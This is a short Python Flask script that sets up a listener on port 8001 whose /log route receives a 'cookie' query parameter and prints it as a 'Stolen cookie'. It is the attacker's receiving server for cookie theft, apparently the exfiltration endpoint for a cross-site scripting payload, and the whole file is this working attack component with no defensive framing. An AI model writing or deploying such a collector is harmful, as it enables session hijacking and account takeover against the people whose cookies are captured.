from flask import Flask, request

app = Flask(__name__)

@app.route('/log')
def log():
    cookie = request.args.get('cookie')
    print(f"[*] Stolen cookie: {cookie}")
    return "OK"

if __name__ == '__main__':
    app.run(port=8001)
